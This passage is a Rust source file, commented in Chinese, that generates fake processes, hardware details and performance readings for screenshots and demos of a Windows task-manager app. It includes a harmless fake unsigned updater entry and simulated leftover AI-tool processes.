//! 假資料：固定數量的假程序，每次取都全部換一組數字。接真資料時換掉這個檔。

use std::collections::{HashMap, HashSet};
use std::sync::Arc;

use tm_core::action::{Action, ServiceOp};
use tm_core::i18n::{self, Lang};
use tm_core::*;

const GB: u64 = 1024 * 1024 * 1024;
const MB: u64 = 1024 * 1024;

/// 示範資料裡使用者看得到的字跟畫面語言走（英文手冊用示範畫面截圖）。
fn pick(zh: &'static str, en: &'static str) -> &'static str {
    match i18n::screen() {
        Lang::Zh => zh,
        Lang::En => en,
    }
}

/// 下面清單裡的中文名稱在英文畫面的說法；其他照原樣。
fn local(name: &str) -> &str {
    let en = match name {
        "檔案總管 FM" => "File Manager FM",
        "Windows 檔案總管" => "Windows Explorer",
        "終端機" => "Terminal",
        "工作管理員 TM" => "Task Manager TM",
        "記事本" => "Notepad",
        "llama.cpp 伺服器" => "llama.cpp server",
        "Microsoft 搜尋索引子" => "Microsoft Windows Search Indexer",
        "Windows 安全性通知圖示" => "Windows Security notification icon",
        "CTF 載入器" => "CTF Loader",
        "Google 更新程式" => "Google Updater",
        "服務主機" => "Service Host",
        "桌面視窗管理員" => "Desktop Window Manager",
        "Windows 工作階段管理員" => "Windows Session Manager",
        "Windows 登入應用程式" => "Windows Logon Application",
        "Windows 驅動程式基礎" => "Windows Driver Foundation",
        "字型驅動程式主機" => "Usermode Font Driver Host",
        "多工緩衝處理器子系統應用程式" => "Spooler SubSystem App",
        _ => return name,
    };
    match i18n::screen() {
        Lang::Zh => name,
        Lang::En => en,
    }
}

/// 應用程式：名稱、檔名、發行者、子程序數、記憶體（MB）。
const APPS: &[(&str, &str, &str, usize, u64)] = &[
    ("Google Chrome", "chrome.exe", "Google LLC", 22, 140),
    (
        "Microsoft Edge",
        "msedge.exe",
        "Microsoft Corporation",
        14,
        110,
    ),
    (
        "Visual Studio Code",
        "Code.exe",
        "Microsoft Corporation",
        11,
        120,
    ),
    ("LINE", "LINE.exe", "LY Corporation", 2, 180),
    (
        "Microsoft Excel",
        "EXCEL.EXE",
        "Microsoft Corporation",
        0,
        260,
    ),
    ("檔案總管 FM", "fm.exe", "Edward", 0, 90),
    (
        "Windows 檔案總管",
        "explorer.exe",
        "Microsoft Corporation",
        0,
        210,
    ),
    (
        "終端機",
        "WindowsTerminal.exe",
        "Microsoft Corporation",
        4,
        70,
    ),
    (
        "ComfyUI",
        "python.exe",
        "Python Software Foundation",
        1,
        2400,
    ),
    ("LM Studio", "LM Studio.exe", "LM Studio", 5, 300),
    ("工作管理員 TM", "tm.exe", "Edward", 0, 60),
    ("記事本", "Notepad.exe", "Microsoft Corporation", 0, 30),
];

const BACKGROUND: &[(&str, &str, &str)] = &[
    (
        "Antimalware Service Executable",
        "MsMpEng.exe",
        "Microsoft Corporation",
    ),
    ("Ollama", "ollama.exe", "Ollama"),
    ("llama.cpp 伺服器", "llama-server.exe", "ggml-org"),
    ("OneDrive", "OneDrive.exe", "Microsoft Corporation"),
    ("NVIDIA Container", "nvcontainer.exe", "NVIDIA Corporation"),
    (
        "AMD External Events Client",
        "atieclxx.exe",
        "Advanced Micro Devices, Inc.",
    ),
    ("COM Surrogate", "dllhost.exe", "Microsoft Corporation"),
    (
        "Runtime Broker",
        "RuntimeBroker.exe",
        "Microsoft Corporation",
    ),
    (
        "Microsoft 搜尋索引子",
        "SearchIndexer.exe",
        "Microsoft Corporation",
    ),
    (
        "Windows 安全性通知圖示",
        "SecurityHealthSystray.exe",
        "Microsoft Corporation",
    ),
    ("CTF 載入器", "ctfmon.exe", "Microsoft Corporation"),
    ("Google 更新程式", "updater.exe", "Google LLC"),
    (
        "Realtek Audio Universal Service",
        "RtkAudUService64.exe",
        "Realtek",
    ),
    ("Widgets", "Widgets.exe", "Microsoft Corporation"),
    ("PowerToys", "PowerToys.exe", "Microsoft Corporation"),
];

const WINDOWS: &[(&str, &str)] = &[
    ("服務主機", "svchost.exe"),
    ("服務主機", "svchost.exe"),
    ("服務主機", "svchost.exe"),
    ("桌面視窗管理員", "dwm.exe"),
    ("Client Server Runtime Process", "csrss.exe"),
    ("Windows 工作階段管理員", "smss.exe"),
    ("Windows 登入應用程式", "winlogon.exe"),
    ("Local Security Authority Process", "lsass.exe"),
    ("WMI Provider Host", "WmiPrvSE.exe"),
    ("Windows 驅動程式基礎", "WUDFHost.exe"),
    ("字型驅動程式主機", "fontdrvhost.exe"),
    ("多工緩衝處理器子系統應用程式", "spoolsv.exe"),
];

/// 假圖示的底色（B, G, R）。
const ICON_COLORS: [[u8; 3]; 6] = [
    [0x34, 0x8c, 0xf2],
    [0x52, 0xa8, 0x1f],
    [0x3b, 0x3b, 0xd8],
    [0xc2, 0x52, 0x8a],
    [0x2e, 0xb8, 0xf2],
    [0x8a, 0x7a, 0x12],
];
const ICON_SIZE: u32 = 32;

/// 圓角色塊中間一個白方塊；角落透明。
fn demo_icon([b, g, r]: [u8; 3]) -> Arc<IconImage> {
    let mut bgra = Vec::with_capacity((ICON_SIZE * ICON_SIZE * 4) as usize);
    for y in 0..ICON_SIZE {
        for x in 0..ICON_SIZE {
            let edge = |v: u32| v.min(ICON_SIZE - 1 - v);
            let pixel = if edge(x) + edge(y) < 5 {
                [0, 0, 0, 0]
            } else if (10..22).contains(&x) && (10..22).contains(&y) {
                [255, 255, 255, 255]
            } else {
                [b, g, r, 255]
            };
            bgra.extend(pixel);
        }
    }
    Arc::new(IconImage {
        width: ICON_SIZE,
        height: ICON_SIZE,
        bgra: bgra.into(),
    })
}

/// xorshift：可重現、不需要套件。
#[derive(Clone)]
struct Random(u64);

impl Random {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }

    /// 0..1
    fn unit(&mut self) -> f32 {
        (self.next() % 10_000) as f32 / 10_000.0
    }

    fn below(&mut self, limit: u64) -> u64 {
        self.next() % limit.max(1)
    }
}

/// 慢慢飄的數值，圖看起來才像真的。
#[derive(Clone, Copy)]
struct Walk {
    value: f32,
    min: f32,
    max: f32,
    step: f32,
}

impl Walk {
    fn new(value: f32, min: f32, max: f32, step: f32) -> Self {
        Self {
            value,
            min,
            max,
            step,
        }
    }

    fn next(&mut self, random: &mut Random) -> f32 {
        let spike = if random.below(40) == 0 { 4.0 } else { 1.0 };
        let delta = (random.unit() - 0.5) * 2.0 * self.step * spike;
        let pull = ((self.min + self.max) * 0.4 - self.value) * 0.03;
        self.value = (self.value + delta + pull).clamp(self.min, self.max);
        self.value
    }
}

#[derive(Clone)]
struct Fake {
    key: ProcessKey,
    info: Arc<ProcessInfo>,
    /// 平常的 CPU 百分比。
    weight: f32,
    memory: u64,
    cpu_seconds: f64,
    ports: Arc<[u16]>,
    status: Status,
    efficiency: bool,
    windows: Arc<[Text]>,
    services: Arc<[(Text, Text)]>,
}

const SAMPLE: &str = "sample-updater.exe";

pub struct DemoSource {
    random: Random,
    processes: Vec<Fake>,
    next_pid: u32,
    next_created: u64,
    hardware: Arc<Hardware>,
    ticks: u64,
    /// 多久換掉一個背景程序；0 是不換。
    pub churn_every: u64,
    cpu: Walk,
    memory: Walk,
    disk: [Walk; 2],
    net: [Walk; 2],
    gpu: Walk,
    npu: Walk,
    icons: Vec<Arc<IconImage>>,
    /// 動作改過的服務（名稱 → 執行中）與啟動項目（名稱 → 已啟用）。
    service_states: HashMap<String, bool>,
    startup_states: HashMap<String, bool>,
    /// 示範的「AI 留下的」與按過「留著」的。
    ai_left: Vec<tm_core::ai_left::AiLeft>,
    ai_kept: Vec<ProcessKey>,
}

impl DemoSource {
    fn service_running(&self, name: &str, normally: bool) -> bool {
        *self.service_states.get(name).unwrap_or(&normally)
    }

    fn remove_tree(&mut self, root: ProcessKey) {
        let mut gone = HashSet::from([root.pid]);
        loop {
            let before = gone.len();
            for process in &self.processes {
                if process.info.parent_pid.is_some_and(|p| gone.contains(&p)) {
                    gone.insert(process.key.pid);
                }
            }
            if gone.len() == before {
                break;
            }
        }
        self.processes.retain(|p| !gone.contains(&p.key.pid));
    }
}

/// 假的網路累計量：傳送取接收的八分之一。
fn traffic(total: u64, each: u64) -> TrafficCount {
    TrafficCount {
        sent: Reading::Value(total / 8),
        received: Reading::Value(total),
        sent_per_interval: Reading::Value(each / 8),
        received_per_interval: Reading::Value(each),
        sent_throughput: Reading::Value(0.1),
        received_throughput: Reading::Value(0.8),
    }
}

fn text(value: &str) -> Text {
    value.into()
}

fn window_title(app: &str) -> String {
    match app {
        "Google Chrome" => pick("收件匣 - Google Chrome", "Inbox - Google Chrome").to_owned(),
        "Microsoft Excel" => pick("活頁簿1 - Excel", "Book1 - Excel").to_owned(),
        "記事本" | "Notepad" => pick("未命名 - 記事本", "Untitled - Notepad").to_owned(),
        _ => app.to_owned(),
    }
}

fn services_of(pid: u32) -> Arc<[(Text, Text)]> {
    const NAMES: [(&str, &str); 5] = [
        ("Dhcp", "DHCP Client"),
        ("Dnscache", "DNS Client"),
        ("AudioSrv", "Windows Audio"),
        ("EventLog", "Windows Event Log"),
        ("wuauserv", "Windows Update"),
    ];
    let first = pid as usize / 4;
    (0..1 + first % 3)
        .map(|i| {
            let (name, display) = NAMES[(first + i) % NAMES.len()];
            (Text::from(name), Text::from(display))
        })
        .collect()
}

impl DemoSource {
    pub fn new(count: usize) -> Self {
        let mut source = Self {
            random: Random(0x2026_1227_5eed),
            processes: Vec::with_capacity(count),
            next_pid: 4,
            next_created: 1,
            hardware: Arc::new(Hardware {
                bios_seconds: Reading::Value(12.3),
                cpu_name: text("AMD Ryzen AI Max+ 395 w/ Radeon 8060S"),
                base_ghz: Reading::Value(3.0),
                sockets: Reading::Value(1),
                cores: Reading::Value(16),
                logical: 32,
                numa_nodes: vec![0; 32],
                virtualization: Reading::Value(true),
                l1_bytes: Reading::Value(1280 * 1024),
                l2_bytes: Reading::Value(16 * MB),
                l3_bytes: Reading::Value(64 * MB),
                memory_total: 96 * GB,
                memory_speed_mts: Reading::Value(8000),
                memory_slots: Reading::Unsupported,
                memory_form: Reading::Value(text(pick("晶片直接焊接", "Soldered"))),
                memory_reserved: Reading::Value(GB / 2),
                memory_maximum: Reading::Value(128 * GB),
                memory_modules: Vec::new(),
                hyper_v: Reading::Value(true),
                virtual_machine: Reading::Value(false),
                virtual_processors: Reading::Unsupported,
            }),
            ticks: 0,
            churn_every: 5,
            cpu: Walk::new(18.0, 3.0, 85.0, 5.0),
            memory: Walk::new(48.0, 40.0, 70.0, 0.6),
            disk: [
                Walk::new(8.0, 0.0, 100.0, 7.0),
                Walk::new(1.0, 0.0, 60.0, 2.0),
            ],
            net: [
                Walk::new(12.0, 0.0, 90.0, 6.0),
                Walk::new(2.0, 0.0, 20.0, 1.5),
            ],
            gpu: Walk::new(22.0, 0.0, 98.0, 8.0),
            npu: Walk::new(6.0, 0.0, 70.0, 5.0),
            icons: ICON_COLORS.into_iter().map(demo_icon).collect(),
            service_states: HashMap::new(),
            startup_states: HashMap::new(),
            ai_left: Vec::new(),
            ai_kept: Vec::new(),
        };
        source.fill(count);
        source
    }

    /// 資安提醒截圖用：加一支假的、放在公用資料夾的未簽章程式。
    pub fn with_security_sample(mut self) -> Self {
        let name = pick("範例更新程式", "Sample updater");
        self.add(name, SAMPLE, "", Category::Background, None, 12, 0.02);
        if let Some(fake) = self.processes.last_mut() {
            let info = Arc::make_mut(&mut fake.info);
            info.path = Reading::Value(format!(r"C:\Users\Public\{SAMPLE}").into());
        }
        self
    }

    /// 加幾個 AI 工具留下來的程式，「AI 留下的」看得到東西。
    pub fn with_ai_left(mut self) -> Self {
        use tm_core::ai_left::{AiLeft, AiTool};
        const HOUR: u64 = 60 * 60 * 1000;
        // （檔名、父是不是上一個、誰開的、主程式已結束、連接埠、小時、記憶體 MB）
        type Sample = (&'static str, bool, AiTool, bool, Option<u16>, u64, u64);
        let samples: [Sample; 4] = [
            ("bash.exe", false, AiTool::Claude, false, None, 31, 9),
            ("powershell.exe", true, AiTool::Claude, false, None, 31, 84),
            ("node.exe", false, AiTool::Codex, true, Some(3000), 52, 210),
            ("tail.exe", false, AiTool::Claude, true, None, 130, 6),
        ];
        let mut parent = None;
        for (image, child, tool, ended, port, hours, mb) in samples {
            self.add(
                image,
                image,
                "",
                Category::Background,
                parent.filter(|_| child),
                mb,
                0.0,
            );
            let Some(fake) = self.processes.last_mut() else {
                continue;
            };
            if let Some(port) = port {
                fake.ports = Arc::from([port]);
            } else {
                fake.ports = Arc::from([]);
            }
            let key = fake.key;
            parent = Some(key.pid);
            match self.ai_left.last_mut().filter(|_| child) {
                Some(row) => {
                    row.members.push(key);
                    row.memory += mb * MB;
                }
                None => self.ai_left.push(AiLeft {
                    key,
                    tool,
                    guessed: false,
                    ended,
                    listening: port.is_some(),
                    terminal: false,
                    quiet: true,
                    age_ms: hours * HOUR,
                    memory: mb * MB,
                    members: vec![key],
                }),
            }
        }
        // 連接埠寫得出容器名稱的例子。
        self.add(
            "Docker Desktop Backend",
            "com.docker.backend.exe",
            "Docker Inc.",
            Category::Background,
            None,
            120,
            0.1,
        );
        if let Some(fake) = self.processes.last_mut() {
            fake.ports = Arc::from([5432, 8080]);
        }
        self
    }

    /// 同一個名稱固定同一張。
    fn icon(&self, name: &str) -> Reading<Arc<IconImage>> {
        let at = name.bytes().map(usize::from).sum::<usize>() % self.icons.len();
        Reading::Value(self.icons[at].clone())
    }

    #[allow(clippy::too_many_arguments)]
    fn add(
        &mut self,
        name: &str,
        image: &str,
        publisher: &str,
        category: Category,
        parent: Option<u32>,
        memory_mb: u64,
        weight: f32,
    ) -> u32 {
        let name = local(name);
        self.next_pid += 4 * (1 + self.random.below(6) as u32);
        self.next_created += 1;
        let pid = self.next_pid;
        let system = category == Category::Windows;
        let path = if image == "explorer.exe" {
            r"C:\Windows\explorer.exe".to_owned()
        } else if system || matches!(image, "dllhost.exe" | "ctfmon.exe" | "RuntimeBroker.exe") {
            format!(r"C:\Windows\System32\{image}")
        } else {
            format!(r"C:\Program Files\{name}\{image}")
        };
        let protected = matches!(
            image,
            "csrss.exe" | "smss.exe" | "lsass.exe" | "MsMpEng.exe"
        );
        let hidden = |value: Text| {
            if protected {
                Reading::NeedsAdmin
            } else {
                Reading::Value(value)
            }
        };
        let command = match image {
            "chrome.exe" | "msedge.exe" if parent.is_some() => {
                format!(
                    "\"{path}\" --type=renderer --renderer-client-id={}",
                    pid % 97
                )
            }
            "svchost.exe" => format!(r"{path} -k netsvcs -p"),
            "python.exe" => format!(r#""{path}" main.py --listen 0.0.0.0 --port 8188"#),
            _ => format!("\"{path}\""),
        };
        let ports: &[u16] = match (image, parent) {
            ("python.exe", None) => &[8188],
            ("ollama.exe", _) => &[11434],
            ("llama-server.exe", _) => &[8009],
            ("LM Studio.exe", None) => &[1234],
            _ => &[],
        };
        let memory = memory_mb * MB * (70 + self.random.below(60)) / 100;
        let services: [&str; 6] = [
            pick("本機系統", "Local System"),
            pick(
                "網路服務 (網路受限)",
                "Network Service (Network Restricted)",
            ),
            "DHCP Client",
            "Windows Audio",
            "DNS Client",
            pick("本機服務 (沒有網路)", "Local Service (No Network)"),
        ];
        let kinds: [&str; 5] = [
            pick("轉譯器", "Renderer"),
            pick("GPU 程序", "GPU process"),
            pick("公用程式", "Utility"),
            pick("副檔名", "Extension"),
            "Crashpad",
        ];
        let role = match image {
            "svchost.exe" => Some(Role::ServiceHost(
                services[self.random.below(6) as usize].into(),
            )),
            "chrome.exe" | "msedge.exe" if parent.is_some() => Some(Role::Child(
                kinds[(self.random.below(9) as usize).saturating_sub(4)].into(),
            )),
            _ => None,
        };
        let word = |value: &str| Reading::Value(Text::from(value));
        let traits = Traits {
            session_id: Reading::Value(u32::from(!system)),
            platform: hidden(tm_core::i18n::code::BITS64.into()),
            elevated: Reading::Value(system),
            uac_virtualization: word(if system {
                tm_core::i18n::code::NOT_ALLOWED
            } else {
                tm_core::i18n::code::DISABLED
            }),
            data_execution_prevention: word(tm_core::i18n::code::ENABLED),
            dpi_awareness: word(if system {
                tm_core::i18n::code::UNAWARE
            } else {
                tm_core::i18n::code::PER_MONITOR_V2
            }),
            isolation: word(if image == "msedge.exe" && parent.is_some() {
                "AppContainer"
            } else {
                ""
            }),
            os_context: word("Windows 10"),
            ..Traits::default()
        };
        let fake = Fake {
            key: ProcessKey {
                pid,
                created: self.next_created,
            },
            info: Arc::new(ProcessInfo {
                kind: ProcessKind::Normal,
                name: name.into(),
                image: image.into(),
                category,
                parent_pid: parent,
                publisher: Reading::Value(publisher.into()),
                signature: Reading::Value(match publisher {
                    "" | "Edward" => tm_core::Signature::Unsigned,
                    _ => tm_core::Signature::Verified,
                }),
                description: Reading::Value(name.into()),
                path: hidden(path.into()),
                command_line: hidden(command.into()),
                user: Reading::Value(if system { "SYSTEM" } else { "demo" }.into()),
                architecture: hidden("x64".into()),
                role,
                // 系統程序大多沒有自己的圖示：兩種樣子都看得到。
                icon: if system {
                    Reading::Unsupported
                } else {
                    self.icon(image)
                },
                traits,
            }),
            weight,
            memory,
            cpu_seconds: self.random.below(3000) as f64,
            ports: ports.into(),
            status: Status::Running,
            // Edge 的子程序與 OneDrive 開效率模式。
            efficiency: (image == "msedge.exe" && parent.is_some()) || image == "OneDrive.exe",
            windows: if category == Category::App && parent.is_none() {
                Arc::from([Text::from(window_title(name))])
            } else {
                Arc::from([])
            },
            services: match image {
                "svchost.exe" => services_of(pid),
                _ => Arc::from([]),
            },
        };
        self.processes.push(fake);
        pid
    }

    fn fill(&mut self, count: usize) {
        'apps: for &(name, image, publisher, children, memory) in APPS {
            let weight = self.random.unit() * 1.6;
            if self.processes.len() >= count {
                break;
            }
            let root = self.add(name, image, publisher, Category::App, None, memory, weight);
            for _ in 0..children {
                if self.processes.len() >= count {
                    break 'apps;
                }
                let weight = self.random.unit() * 0.25;
                self.add(
                    name,
                    image,
                    publisher,
                    Category::App,
                    Some(root),
                    memory / 3 + 10,
                    weight,
                );
            }
        }
        let windows = (count.saturating_sub(self.processes.len())) * 2 / 5;
        while self.processes.len() + windows < count {
            self.add_background();
        }
        while self.processes.len() < count {
            let (name, image) = WINDOWS[self.processes.len() % WINDOWS.len()];
            let weight = if image == "dwm.exe" { 1.2 } else { 0.04 };
            let memory = 3 + self.random.below(40);
            self.add(
                name,
                image,
                "Microsoft Corporation",
                Category::Windows,
                None,
                memory,
                weight,
            );
        }
    }

    fn add_background(&mut self) {
        // 前三名（防毒、本地 AI 的伺服器）很吃資源，只各放一個；之後從其他的挑。
        const HEAVY: usize = 3;
        let index = HEAVY + self.random.below((BACKGROUND.len() - HEAVY) as u64) as usize;
        // 每一種先各放一個。
        let index = BACKGROUND
            .iter()
            .position(|&(_, image, _)| !self.processes.iter().any(|p| &*p.info.image == image))
            .unwrap_or(index);
        let (name, image, publisher) = BACKGROUND[index];
        let (memory, weight) = match image {
            "llama-server.exe" => (5200, 2.5),
            "ollama.exe" => (900, 0.3),
            "MsMpEng.exe" => (320, 0.8),
            _ => (4 + self.random.below(60), 0.05),
        };
        self.add(
            name,
            image,
            publisher,
            Category::Background,
            None,
            memory,
            weight,
        );
    }

    fn sample_process(&mut self, index: usize) -> Process {
        let random = &mut self.random;
        let fake = &mut self.processes[index];
        let busy = fake.weight > 0.3 || random.below(12) == 0;
        let mut cpu = if busy {
            fake.weight * (0.3 + random.unit() * 1.6) + random.unit() * 0.2
        } else {
            0.0
        };
        if fake.status == Status::Suspended {
            cpu = 0.0;
        }
        fake.cpu_seconds += f64::from(cpu) * 0.32;
        let memory = fake.memory + random.below(fake.memory / 40 + MB) - fake.memory / 80;
        let protected = matches!(fake.info.path, Reading::NeedsAdmin);
        let system = fake.info.category == Category::Windows;
        let image = &*fake.info.image;
        let ai = matches!(image, "llama-server.exe" | "ollama.exe" | "python.exe");
        let disk = if random.below(10) == 0 {
            random.below(3 * MB)
        } else {
            0
        };
        let talks = matches!(
            image,
            "chrome.exe" | "msedge.exe" | "OneDrive.exe" | "LINE.exe"
        );
        let network = if talks && random.below(5) == 0 {
            random.below(6_000_000)
        } else {
            0
        };
        let gpu = if ai {
            2.0 + random.unit() * 9.0
        } else if image == "dwm.exe" || (busy && talks) {
            random.unit() * 4.0
        } else {
            0.0
        };
        let npu = if image == "llama-server.exe" {
            Reading::Value(random.unit() * 9.0)
        } else {
            Reading::Value(0.0)
        };
        let power = match cpu + gpu / 4.0 + disk as f32 / (MB as f32) {
            x if x < 0.4 => PowerLevel::VeryLow,
            x if x < 2.0 => PowerLevel::Low,
            x if x < 6.0 => PowerLevel::Moderate,
            x if x < 15.0 => PowerLevel::High,
            _ => PowerLevel::VeryHigh,
        };
        let trend = power.min(PowerLevel::Moderate);
        let trend_score = match trend {
            PowerLevel::VeryLow => 0.0,
            level => tm_core::power::LIMITS[level as usize - 1],
        };
        let gated = |value: u64| {
            if protected {
                Reading::NeedsAdmin
            } else {
                Reading::Value(value)
            }
        };
        let threads = 3 + (fake.key.pid % 29) + u32::from(busy);
        Process {
            key: fake.key,
            info: fake.info.clone(),
            status: fake.status,
            efficiency: fake.efficiency,
            cpu: Reading::Value(cpu),
            cpu_seconds: Reading::Value(fake.cpu_seconds as u64),
            memory: Reading::Value(memory),
            working_set: Reading::Value(memory + memory / 4),
            commit: gated(memory + memory / 6),
            disk: Reading::Value(disk),
            // 每個程式的網路要系統管理員；假資料讓自己帳號的看得到，兩種樣子都有。
            network: if system || protected {
                Reading::NeedsAdmin
            } else {
                Reading::Value(network)
            },
            gpu: Reading::Value(gpu),
            gpu_engines: if gpu > 0.0 {
                Arc::from([(
                    GpuEngineId {
                        adapter: 0,
                        physical: 0,
                        engine: u32::from(ai),
                    },
                    gpu,
                )])
            } else {
                Arc::from([])
            },
            gpu_engine: if gpu > 0.0 {
                Reading::Value(text(if ai { "GPU 0 - Compute" } else { "GPU 0 - 3D" }))
            } else {
                Reading::Unsupported
            },
            npu,
            npu_engine: if image == "llama-server.exe" {
                Reading::Value(text("NPU 0 - Compute"))
            } else {
                Reading::Unsupported
            },
            power: Reading::Value(power),
            power_trend: Reading::Value(trend),
            power_trend_score: trend_score,
            threads: Reading::Value(threads),
            handles: gated(u64::from(threads) * 23 + 60).map(|v| v as u32),
            ports: fake.ports.clone(),
            windows: fake.windows.clone(),
            services: fake.services.clone(),
            counters: Counters {
                cpu_utility: Reading::Value(cpu * 1.18),
                cycles: gated((fake.cpu_seconds * 3.2e9) as u64),
                cpu_100ns: Reading::Value((fake.cpu_seconds * 1e7) as u64),
                peak_working_set: Reading::Value(fake.memory * 3 / 2),
                working_set_delta: Reading::Value(memory as i64 - fake.memory as i64),
                private_working_set: Reading::Value(memory),
                shared_working_set: Reading::Value(memory / 4),
                paged_pool: gated(memory / 400),
                nonpaged_pool: gated(memory / 2000),
                page_faults: Reading::Value(memory / 2048),
                page_fault_delta: Reading::Value(random.below(30)),
                base_priority: Reading::Value(if system {
                    Priority::High
                } else {
                    Priority::Normal
                }),
                user_objects: gated(u64::from(threads)).map(|v| v as u32),
                gdi_objects: gated(u64::from(threads) * 3).map(|v| v as u32),
                io_reads: gated(memory / 9000),
                io_writes: gated(memory / 17000),
                io_other: gated(memory / 5000),
                io_read_bytes: gated(memory * 3),
                io_write_bytes: gated(memory),
                io_other_bytes: gated(memory / 3),
                network_external: if system || protected {
                    Reading::NeedsAdmin
                } else {
                    Reading::Value(network)
                },
                power_throttling: Reading::Value(fake.efficiency),
                gpu_dedicated: Reading::Value(if ai { memory * 2 } else { 0 }),
                gpu_shared: Reading::Value(if ai { memory / 5 } else { 0 }),
                npu_dedicated: Reading::Unsupported,
                npu_shared: Reading::Value(if image == "llama-server.exe" {
                    256 * MB
                } else {
                    0
                }),
            },
        }
    }

    fn churn(&mut self) {
        if self.churn_every == 0 || !self.ticks.is_multiple_of(self.churn_every) {
            return;
        }
        let parents: HashSet<u32> = self
            .processes
            .iter()
            .filter_map(|p| p.info.parent_pid)
            .collect();
        let candidates: Vec<usize> = (0..self.processes.len())
            .filter(|&i| {
                let p = &self.processes[i];
                p.info.category == Category::Background
                    && p.info.image.as_ref() != SAMPLE
                    && p.ports.is_empty()
                    && !self.ai_left.iter().any(|row| row.members.contains(&p.key))
                    && !parents.contains(&p.key.pid)
            })
            .collect();
        if !candidates.is_empty() {
            let victim = candidates[self.random.below(candidates.len() as u64) as usize];
            self.processes.swap_remove(victim);
            self.add_background();
        }
    }

    fn accelerator(
        &mut self,
        name: &str,
        model: &str,
        load: f32,
        engines: &[&str],
    ) -> AcceleratorSample {
        let mut list = Vec::with_capacity(engines.len());
        for (i, engine) in engines.iter().enumerate() {
            let share = if i == 0 {
                load
            } else {
                load * self.random.unit() * 0.5
            };
            list.push((
                text(engine),
                Reading::Value(share),
                GpuEngineId {
                    adapter: 0,
                    physical: 0,
                    engine: i as u32,
                },
            ));
        }
        let gpu = engines.len() > 1;
        // 拍手冊用：`TM_DEMO_GPU=asleep` 讓示範顯示卡休眠。
        let asleep = name.starts_with("GPU")
            && std::env::var_os("TM_DEMO_GPU").is_some_and(|v| v == "asleep");
        AcceleratorSample {
            adapter_id: 0,
            name: text(name),
            model: text(model),
            integrated: Reading::Value(gpu),
            utilization: Reading::Value(load),
            engines: list,
            dedicated_used: if gpu {
                Reading::Value(17 * GB + self.random.below(GB / 4))
            } else {
                Reading::Unsupported
            },
            dedicated_total: if gpu {
                Reading::Value(32 * GB)
            } else {
                Reading::Unsupported
            },
            shared_used: Reading::Value(if gpu { 2 * GB } else { GB / 3 }),
            shared_total: Reading::Value(48 * GB),
            asleep: gpu && asleep,
            temperature_c: if gpu && asleep {
                Reading::Value(45.0)
            } else if gpu {
                Reading::Value(42.0 + load * 0.3)
            } else {
                Reading::Unsupported
            },
            driver_version: Reading::Value(text(if gpu {
                "32.0.23027.2005"
            } else {
                "32.0.203.314"
            })),
            directx: Reading::Value(text(if gpu { "12 (FL 12.1)" } else { "12 (Core)" })),
            location: Reading::Value(text(pick(
                "PCI 匯流排 197，裝置 0，功能 0",
                "PCI bus 197, device 0, function 0",
            ))),
            driver_date: Reading::Value(text("2026/11/18")),
            reserved_memory: if gpu {
                Reading::Value(512 * MB)
            } else {
                Reading::Unsupported
            },
            link: gpu.then_some(0),
        }
    }

    fn perf(&mut self, processes: &[Process]) -> PerfSample {
        let cpu = self.cpu.next(&mut self.random);
        let kernel = cpu * (0.2 + self.random.unit() * 0.1);
        let logical = (0..self.hardware.logical)
            .map(|i| {
                let bias = if i % 2 == 0 { 1.3 } else { 0.7 };
                Some((cpu * bias * (0.4 + self.random.unit() * 1.2)).min(100.0))
            })
            .collect();
        let memory_percent = self.memory.next(&mut self.random);
        let total = self.hardware.memory_total;
        let in_use = (total as f64 * f64::from(memory_percent) / 100.0) as u64;
        let modified = 600 * MB + self.random.below(100 * MB);
        let standby = (total - in_use) * 2 / 3;
        let free = total - in_use - standby - modified;
        let disks = [
            (
                pick("磁碟 0 (C:)", "Disk 0 (C:)"),
                "Samsung SSD 990 PRO 2TB",
                2000,
            ),
            (pick("磁碟 1 (D:)", "Disk 1 (D:)"), "Crucial T500 4TB", 4000),
        ]
        .into_iter()
        .enumerate()
        .map(|(i, (name, model, gb))| {
            let active = self.disk[i].next(&mut self.random);
            DiskSample {
                disk_number: i as u32,
                name: text(name),
                model: text(model),
                kind: Reading::Value(text("SSD (NVMe)")),
                capacity: Reading::Value(gb * 1_000_000_000),
                active: Reading::Value(active),
                read: Reading::Value((active * 900_000.0) as u64),
                write: Reading::Value((active * 400_000.0) as u64),
                response_ms: Reading::Value(0.2 + active / 80.0),
                formatted: Reading::Value(gb * 999_000_000),
                system_disk: Reading::Value(i == 0),
                page_file: Reading::Value(i == 0),
                space_reads: self.ticks / 30,
                volumes: vec![tm_core::Volume {
                    locked: false,
                    letter: text(if i == 0 { "C:" } else { "D:" }),
                    free: gb * 1_000_000_000 / if i == 0 { 4 } else { 20 },
                    total: gb * 999_000_000,
                }],
                temperature_c: Reading::Value(38.0 + 6.0 * i as f32),
                id: None,
                asleep: false,
            }
        })
        .collect();
        let networks = [
            ("Wi-Fi", "MediaTek Wi-Fi 7 MT7925"),
            (pick("乙太網路", "Ethernet"), "Realtek 5GbE"),
        ]
        .into_iter()
        .enumerate()
        .map(|(i, (name, adapter))| {
            let load = self.net[i].next(&mut self.random);
            let wifi = i == 0;
            let link: u64 = if wifi { 1_200_000_000 } else { 5_000_000_000 };
            NetworkSample {
                is_virtual: false,
                interface_id: i as u64 + 1,
                name: text(name),
                adapter: text(adapter),
                send_bps: Reading::Value((load * 90_000.0) as u64),
                receive_bps: Reading::Value((load * 800_000.0) as u64),
                ssid: if wifi {
                    Reading::Value(text("Home-WiFi"))
                } else {
                    Reading::Unsupported
                },
                signal_percent: if wifi {
                    Reading::Value(82)
                } else {
                    Reading::Unsupported
                },
                ipv4: Reading::Value(text(if wifi { "192.168.1.10" } else { "192.168.1.11" })),
                ipv6: Reading::Value(text("fe80::1c2a:9f11:3b7d:44e1")),
                connected: true,
                connection_type: Reading::Value(text(if wifi {
                    "802.11be"
                } else {
                    tm_core::i18n::code::ETHERNET
                })),
                dns_name: Reading::Value(text("lan")),
                domain_name: if wifi {
                    Reading::Value(text("home.lan"))
                } else {
                    Reading::Unsupported
                },
                device_name: if wifi {
                    Reading::Value(text(pick("假裝置名稱", "Demo device")))
                } else {
                    Reading::Unsupported
                },
                provider: if wifi {
                    Reading::Value(text(pick("假電信", "Demo Mobile")))
                } else {
                    Reading::Unsupported
                },
                // 網路欄標題的百分比＝最忙那張卡占連線速度多少。
                details: NetworkDetails {
                    link_bps: Reading::Value(link),
                    utilization: Reading::Value(load * 890_000.0 / link as f32 * 100.0),
                    state: Reading::Value(true),
                    // 累計與每秒的量是編的，只為了讓詳細資料表格有東西。
